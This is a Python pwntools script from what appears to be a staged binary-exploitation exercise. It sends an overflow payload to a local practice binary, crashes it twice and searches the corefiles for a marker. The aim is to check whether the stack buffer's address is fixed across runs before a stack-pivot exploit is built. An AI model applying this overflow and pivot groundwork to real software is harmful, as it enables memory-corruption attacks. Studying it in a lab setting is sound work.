"""
M5 / x86-64, continued: before building a stack-pivot exploit (redirecting
through copyData's own `leave; ret` so RSP ends up pointing into main's
`buffer`, which holds our full, null-byte-UNRESTRICTED fread'd content),
two things need confirming empirically rather than assumed:

1. Is the stack address of `buffer` the same across separate runs of the
   binary? If ASLR is randomizing the stack, a hardcoded pivot target
   won't work run to run, and that needs fixing before anything else here
   is worth building.
2. What IS that address -- found by planting a recognisable marker as the
   first bytes of the file (which land verbatim at the start of `buffer`,
   since that copy goes through fread, not the null-sensitive strcpy) and
   searching for it directly in the resulting corefile's memory.

Runs the same crash twice and compares where the marker turned up both
times, rather than trusting a single run or a /proc file.

Binary path is resolved from this script's own location, not the current
working directory, so this can be run from anywhere (src/x64's own
earlier scripts only work from src/x64 itself -- this one is hardened
against the same class of cwd mistake that bit M1's offset_finder.py).
"""
import os
import shutil
import tempfile

from pwn import context, process

context.arch = 'amd64'

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
BINARY = os.path.abspath(os.path.join(SCRIPT_DIR, '..', '..', 'targets', 'vuln3-64'))
MARKER = b'M' * 8


def run_once():
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        os.chdir(scratch_dir)

        payload = MARKER
        payload += b'A' * (32 - len(payload))   # pad up to the saved-RBP slot
        payload += b'C' * 8                      # dummy saved RBP (just need a crash)
        payload += b'D' * 8                      # dummy return address
        payload += b'A' * (300 - len(payload))   # same total length as every
                                                   # other crash test so far

        with open('marker_file', 'wb') as f:
            f.write(payload)

        p = process([BINARY, 'marker_file'])
        p.wait()
        core = p.corefile

        return list(core.search(MARKER))
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


def main():
    print(f"using binary: {BINARY}")
    hits1 = run_once()
    hits2 = run_once()

    print(f"run 1: marker found at {[hex(a) for a in hits1]}")
    print(f"run 2: marker found at {[hex(a) for a in hits2]}")

    if hits1 and hits2 and hits1 == hits2:
        print("DETERMINISTIC: same address both runs -- a hardcoded pivot target is viable")
    elif hits1 and hits2:
        print("NOT DETERMINISTIC: addresses differ between runs (stack ASLR is active) -- "
              "need to disable ASLR before a hardcoded pivot target will work")
    else:
        print("marker not found in one or both corefiles -- inspect manually")


if __name__ == '__main__':
    main()
